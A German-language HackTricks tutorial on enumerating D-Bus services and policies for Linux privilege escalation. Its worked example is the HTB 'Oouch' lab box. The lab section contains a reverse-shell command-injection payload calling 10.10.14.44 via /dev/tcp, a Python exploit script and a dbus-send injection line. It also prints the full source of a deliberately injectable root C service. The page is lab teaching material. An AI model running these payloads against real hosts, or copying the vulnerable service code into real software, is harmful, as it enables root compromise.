# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Bus-Aufzählung und Befehlseinschleusung zur Rechteausweitung

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**GUI-Aufzählung**

D-Bus dient in Ubuntu-Desktopumgebungen als Vermittler für die Interprozesskommunikation (IPC). Unter Ubuntu sind mehrere gleichzeitig betriebene Nachrichtenbusse zu beobachten: der Systembus, der hauptsächlich von **privilegierten Diensten verwendet wird, um systemweit relevante Dienste bereitzustellen**, und ein Sitzungsbus für jeden angemeldeten Benutzer, der nur für den jeweiligen Benutzer relevante Dienste bereitstellt. Der Schwerpunkt liegt hier vor allem auf dem Systembus, da dieser mit Diensten verknüpft ist, die mit höheren Rechten (z. B. als root) ausgeführt werden, und unser Ziel die Rechteausweitung ist. Zu beachten ist, dass die D-Bus-Architektur für jeden Sitzungsbus einen „Router“ verwendet, der Clientnachrichten an die entsprechenden Dienste weiterleitet. Maßgeblich ist dabei die Adresse, die der Client für den Dienst angibt, mit dem er kommunizieren möchte.<sup>[[1]](#references)</sup>

D-Bus-Dienste werden durch die von ihnen bereitgestellten **Objekte** und **Schnittstellen** definiert. Objekte lassen sich mit Klasseninstanzen in herkömmlichen objektorientierten Programmiersprachen vergleichen; jede Instanz wird durch einen eindeutigen **Objektpfad** identifiziert. Dieser Pfad identifiziert, ähnlich einem Dateisystempfad, jedes vom Dienst bereitgestellte Objekt eindeutig. Eine für die Recherche wichtige Schnittstelle ist **org.freedesktop.DBus.Introspectable** . Sie umfasst eine einzelne Methode namens Introspect. Diese Methode gibt eine XML-Darstellung der unterstützten Methoden, Signale und Eigenschaften des Objekts zurück. Hier liegt der Schwerpunkt auf den Methoden; Eigenschaften und Signale werden ausgelassen.

Für die Kommunikation mit der D-Bus-Schnittstelle wurden zwei Werkzeuge verwendet: das CLI-Werkzeug **gdbus** , mit dem sich von D-Bus bereitgestellte Methoden einfach in Skripten aufrufen lassen, und [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), ein GUI-Werkzeug auf Python-Basis, das dafür entwickelt wurde, die auf den einzelnen Bussen verfügbaren Dienste aufzulisten und die in jedem Dienst enthaltenen Objekte anzuzeigen.

```bash
sudo apt-get install d-feet
```

Wenn Sie den **Sitzungsbus** prüfen, ermitteln Sie zuerst die aktuelle Adresse:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Das erste Bild zeigt die beim D-Bus-Systembus registrierten Dienste. **org.debin.apt** ist hervorgehoben, nachdem die Schaltfläche „System Bus“ ausgewählt wurde. D-Feet fragt diesen Dienst nach Objekten ab und zeigt für die im zweiten Bild ausgewählten Objekte Schnittstellen, Methoden, Eigenschaften und Signale an. Auch die Signatur jeder Methode wird aufgeführt.

Besonders nützlich ist die Anzeige der **Prozess-ID (PID)** und der **Befehlszeile** des Dienstes. Damit lässt sich feststellen, ob der Dienst mit erhöhten Rechten ausgeführt wird – ein wichtiger Aspekt für die Relevanz der Recherche.

**Mit D-Feet lassen sich auch Methoden aufrufen**: Benutzer können Python-Ausdrücke als Parameter eingeben, die D-Feet vor der Übergabe an den Dienst in D-Bus-Typen umwandelt.

Beachten Sie jedoch, dass **für manche Methoden eine Authentifizierung erforderlich ist** , bevor sie aufgerufen werden können. Diese Methoden lassen wir außer Acht, da wir zunächst ohne Zugangsdaten unsere Rechte ausweiten möchten.

Beachten Sie außerdem, dass einige Dienste bei einem anderen D-Bus-Dienst namens org.freedeskto.PolicyKit1 abfragen, ob einem Benutzer bestimmte Aktionen gestattet werden sollen.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Aufzählung über die Befehlszeile**

### <span class="translation-source-anchor" id="list-service-objects"></span>Dienstobjekte auflisten

Geöffnete D-Bus-Schnittstellen lassen sich wie folgt auflisten:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Dienste, die als **`(activatable)`** gekennzeichnet sind, sind besonders interessant, weil sie **noch nicht laufen**, aber eine Bus-Anfrage sie bei Bedarf starten kann. Beschränken Sie sich nicht auf `busctl list`; ordnen Sie diese Namen den tatsächlichen Binärdateien zu, die sie ausführen würden.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

So lässt sich schnell feststellen, welcher `Exec=`-Pfad für einen aktivierbaren Namen gestartet wird und unter welcher Identität. Ist die Binärdatei oder ihre Ausführungskette nur unzureichend geschützt, kann auch ein inaktiver Dienst zur Möglichkeit für eine Rechteausweitung werden.

Ordnen Sie bei einem privilegierten USB-Imaging-Dienst seinen System-Bus-Namen der **effektiven** Richtlinie für die Aktion zum Schreiben des Abbilds zu. Eine ältere Herstellerrichtlinie kann einer administrativen Unix-Gruppe `ResultActive=yes` ohne Passwortabfrage gewähren; vergewissern Sie sich, dass das aktuelle Konto zu dieser Gruppe gehört, die Sitzung aktiv ist, die Regel tatsächlich geladen und nicht überschrieben wurde, und der installierte Helfer weiterhin vom Aufrufer festgelegte Quell- und Zielpfade akzeptiert. Der Dienstdeskriptor oder eine alte Paketversion allein beweist keinen beliebigen Dateizugriff. Ein fehlender Aktivierungsdeskriptor schließt auch einen bereits laufenden Dienst nicht aus. Untersuchen Sie feste Richtlinien- und Dienstdateien, ohne die Methode zum Schreiben des Abbilds aufzurufen; siehe die [ursprüngliche Dienstanalyse](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Verbindungen

[Aus Wikipedia:](https://en.wikipedia.org/wiki/D-Bus) Wenn ein Prozess eine Verbindung zu einem Bus herstellt, weist der Bus dieser Verbindung einen speziellen Bus-Namen zu, der als _eindeutiger Verbindungsname_ bezeichnet wird. Bus-Namen dieses Typs sind unveränderlich – es ist garantiert, dass sie sich nicht ändern, solange die Verbindung besteht – und, was noch wichtiger ist, sie können während der Lebensdauer des Busses nicht wiederverwendet werden. Das bedeutet, dass einer anderen Verbindung zu diesem Bus niemals derselbe eindeutige Verbindungsname zugewiesen wird, selbst wenn derselbe Prozess die Verbindung zum Bus beendet und eine neue herstellt. Eindeutige Verbindungsnamen sind leicht zu erkennen, da sie mit dem ansonsten unzulässigen Doppelpunktzeichen beginnen.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Informationen zu Dienstobjekten

Anschließend können Sie Informationen zur Schnittstelle abrufen mit:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Ordnen Sie den Bus-Namen außerdem seiner `systemd`-Unit und dem Pfad zur ausführbaren Datei zu:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Damit wird die entscheidende praktische Frage bei einer Rechteausweitung beantwortet: **Welche tatsächliche Binärdatei und welche Unit führen die Aktion aus, wenn ein Methodenaufruf erfolgreich ist?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Schnittstellen eines Dienstobjekts auflisten

Sie benötigen ausreichende Berechtigungen.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Schnittstelle eines Dienstobjekts introspektieren

Beachten Sie, dass in diesem Beispiel die zuletzt mithilfe des Parameters `tree` ermittelte Schnittstelle ausgewählt wurde (_siehe vorherigen Abschnitt_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Beachten Sie die Methode `.Block` der Schnittstelle `htb.oouch.Block` (diejenige, an der wir interessiert sind). Das „s“ in den anderen Spalten kann bedeuten, dass ein String erwartet wird.

Bevor Sie etwas Gefährliches ausprobieren, prüfen Sie zunächst eine **leseorientierte** oder anderweitig risikoarme Methode. So lassen sich drei Fälle klar unterscheiden: falsche Syntax, erreichbar, aber verweigert, oder erreichbar und zugelassen.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>D-Bus-Methoden mit Richtlinien und Aktionen abgleichen

Die Introspektion zeigt Ihnen, **was** Sie aufrufen können, aber nicht, **warum** ein Aufruf erlaubt oder verweigert wird. Für eine echte Privesc-Triage müssen Sie in der Regel **drei Ebenen gemeinsam** untersuchen:

1. **Aktivierungsmetadaten** (`.service`-Dateien oder `SystemdService=`), um herauszufinden, welche Binärdatei und welche Unit tatsächlich ausgeführt werden.
2. **D-Bus-XML-Richtlinien** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`), um herauszufinden, wer `own`, `send_destination` oder `receive_sender` darf.
3. **Polkit-Aktionsdateien** (`/usr/share/polkit-1/actions/*.policy`), um das standardmäßige Autorisierungsmodell kennenzulernen (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Nützliche Befehle:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

Gehen Sie **nicht** von einer 1:1-Zuordnung zwischen einer D-Bus-Methode und einer Polkit-Aktion aus. Dieselbe Methode kann je nach geändertem Objekt oder Laufzeitkontext eine andere Aktion auswählen. Der praktische Ablauf sieht daher so aus:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` ausführen und die relevanten `.policy`-Dateien durchsuchen
3. risikoarme Live-Tests mit `busctl call`, `gdbus call` oder `dbusmap --enable-probes --null-agent`

Proxy- oder Kompatibilitätsdienste verdienen besondere Aufmerksamkeit. Ein **als Root laufender Proxy** , der Anfragen über seine eigene, zuvor aufgebaute Verbindung an einen anderen D-Bus-Dienst weiterleitet, kann dazu führen, dass das Backend jede Anfrage als von UID 0 stammend behandelt, sofern die Identität des ursprünglichen Aufrufers nicht erneut überprüft wird.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Überwachungs-/Aufzeichnungsschnittstelle

Mit ausreichenden Berechtigungen (die Berechtigungen `send_destination` und `receive_sender` allein reichen nicht aus) können Sie eine **D-Bus-Kommunikation überwachen**.

Um eine **Kommunikation** zu **überwachen** , müssen Sie **Root sein.** Wenn Sie als Root weiterhin Probleme haben, lesen Sie [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) und [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Wenn Sie wissen, wie eine D-Bus-Konfigurationsdatei so eingerichtet wird, dass **Benutzer ohne Root-Rechte die Kommunikation mitschneiden können** , **kontaktieren Sie mich bitte**!

Verschiedene Möglichkeiten zur Überwachung:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

Im folgenden Beispiel wird die Schnittstelle `htb.oouch.Block` überwacht und **die Nachricht „**_**lalalalal**_**“ wird durch Fehlkommunikation gesendet**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Mit `capture` statt `monitor` können Sie die Ergebnisse in einer **pcapng** -Datei speichern, die Wireshark öffnen kann:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Das ganze Rauschen herausfiltern <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Wenn auf dem Bus einfach zu viele Informationen anfallen, geben Sie eine Match-Regel wie diese an:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Es können mehrere Regeln angegeben werden. Wenn eine Nachricht auf _eine beliebige_ der Regeln zutrifft, wird sie ausgegeben. Zum Beispiel:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Weitere Informationen zur Syntax von Match-Regeln finden Sie in der [D-Bus-Dokumentation](http://dbus.freedesktop.org/doc/dbus-specification.html).<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Mehr

`busctl` bietet noch mehr Optionen. [**Hier finden Sie alle**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Verwundbares Szenario**

Als Benutzer **qtc im Host „oouch“ von HTB** findest du eine **unerwartete D-Bus-Konfigurationsdatei** unter _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Aus der vorherigen Konfiguration geht hervor, dass **du der Benutzer `root` oder `www-data` sein musst, um über diese D-BUS-Kommunikation Informationen zu senden und zu empfangen** .

Als Benutzer **qtc** im Docker-Container **aeb4525789d8** findest du in der Datei _/code/oouch/routes.py._ Code im Zusammenhang mit D-Bus. Dieser Code ist interessant:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Wie du sehen kannst, **wird eine Verbindung zu einer D-Bus-Schnittstelle hergestellt** und die „client_ip“ an die **Funktion „Block“** gesendet.

Auf der anderen Seite der D-Bus-Verbindung läuft eine kompilierte C-Binärdatei. Dieser Code **lauscht** auf der D-Bus-Verbindung **auf IP-Adressen und ruft die Funktion `system` über iptables auf, um die angegebene IP-Adresse zu blockieren** .\
**Der Aufruf von `system` ist absichtlich anfällig für Command Injection**, sodass eine Payload wie die folgende eine Reverse Shell erzeugt: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Exploit ausführen

Am Ende dieser Seite findest du den **vollständigen C-Code der D-Bus-Anwendung**. Darin kannst du in den Zeilen 91–97 sehen, **wie der `D-Bus object path`** **und der `interface name`** **registriert** werden. Diese Informationen sind erforderlich, um Informationen an die D-Bus-Verbindung zu senden:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Außerdem kannst du in Zeile 57 sehen, dass die **einzige registrierte Methode** für diese D-Bus-Kommunikation `Block`(_**Deshalb werden die Payloads im folgenden Abschnitt an das Dienstobjekt `htb.oouch.Block`, die Schnittstelle `/htb/oouch/Block` und die Methode `Block` gesendet**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Der folgende Python-Code sendet die Payload über `block_iface.Block(runme)` an die D-Bus-Verbindung und die Methode `Block` (_beachte, dass der Code aus dem vorherigen Codeabschnitt stammt_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl und dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` ist ein Werkzeug zum Senden von Nachrichten an den „Message Bus“.
- Message Bus – Eine Software, mit der Systeme die Kommunikation zwischen Anwendungen vereinfachen. Das Konzept ist mit einer Message Queue verwandt (Nachrichten werden der Reihe nach angeordnet), beim Message Bus werden Nachrichten jedoch nach einem Abonnementmodell und außerdem sehr schnell versendet.
- Mit dem Tag „-system“ wird angegeben, dass es sich um eine Systemnachricht und nicht um eine Sitzungsnachricht handelt (Standardeinstellung).
- Mit dem Tag „–print-reply“ wird unsere Nachricht korrekt ausgegeben und etwaige Antworten werden in einem für Menschen lesbaren Format empfangen.
- „–dest=Dbus-Interface-Block“: die Adresse der D-Bus-Schnittstelle.
- „–string:“ – der Nachrichtentyp, den wir an die Schnittstelle senden möchten. Es gibt verschiedene Formate zum Senden von Nachrichten, etwa double, bytes, booleans, int und objpath. Dabei ist der „Objektpfad“ nützlich, wenn wir einen Dateipfad an die D-Bus-Schnittstelle übergeben möchten. In diesem Fall können wir eine spezielle Datei (FIFO) verwenden, um einen Befehl unter dem Namen einer Datei an die Schnittstelle zu übergeben. „string:;“ – Damit wird der Objektpfad erneut aufgerufen, an dessen Stelle wir die FIFO-Datei/den Befehl für die Reverse Shell platzieren.

_Beachten Sie, dass in `htb.oouch.Block.Block` der erste Teil (`htb.oouch.Block`) auf das Dienstobjekt verweist und der letzte Teil (`.Block`) den Methodennamen bezeichnet._

### C-Code

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Hilfswerkzeuge für die automatisierte Enumeration (2023–2025)

Die manuelle Enumeration einer großen D-Bus-Angriffsfläche mit `busctl`/`gdbus` wird schnell mühsam. Zwei kleine, in den letzten Jahren veröffentlichte FOSS-Tools können bei Red-Team- oder CTF-Einsätzen für mehr Tempo sorgen:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap („Nmap für D-Bus“)
* Autor: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* In C geschrieben; eine einzelne statische Binärdatei (<50 kB), die alle Objektpfade durchläuft, das `Introspect`-XML abruft und den zuständigen PID/UID zuordnet.<sup>[[5]](#references)</sup>
* Nützliche Optionen:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Das Tool kennzeichnet ungeschützte bekannte Namen mit `!` und macht so sofort Dienste sichtbar, die Sie *übernehmen* können, oder Methodenaufrufe, die von einer Shell ohne besondere Rechte erreichbar sind.

### uptux.py
* Autor: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Ein reines Python-Skript, das in systemd-Units nach *beschreibbaren* Pfaden **und** in übermäßig permissiven D-Bus-Richtliniendateien sucht (z. B. `send_destination="*"`).<sup>[[6]](#references)</sup>
* Schnelle Anwendung:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* Das D-Bus-Modul durchsucht die folgenden Verzeichnisse und hebt alle Dienste hervor, die von einem normalen Benutzer gefälscht oder gekapert werden können:
  * `/etc/dbus-1/system.d/` und `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (Überschreibungen des Anbieters)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Bemerkenswerte Fehler zur Rechteausweitung in D-Bus (2024–2025)

Wer kürzlich veröffentlichte CVEs im Blick behält, erkennt ähnliche unsichere Muster in benutzerdefiniertem Code leichter. Zwei gute aktuelle Beispiele sind:<sup>[[2]](#references)[[3]](#references)</sup>

| Jahr | CVE | Komponente | Ursache | Offensive Erkenntnis |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Der als Root ausgeführte Dienst stellte eine D-Bus-Schnittstelle bereit, die unprivilegierte Benutzer neu konfigurieren konnten – einschließlich des Ladens von angreifergesteuertem Makroverhalten. | Wenn ein Daemon **Geräte-, Profil- und Konfigurationsverwaltung** auf dem Systembus bereitstellt, sollten beschreibbare Konfigurationen und Makrofunktionen als Möglichkeiten zur Codeausführung behandelt werden, nicht einfach als „Einstellungen“. |
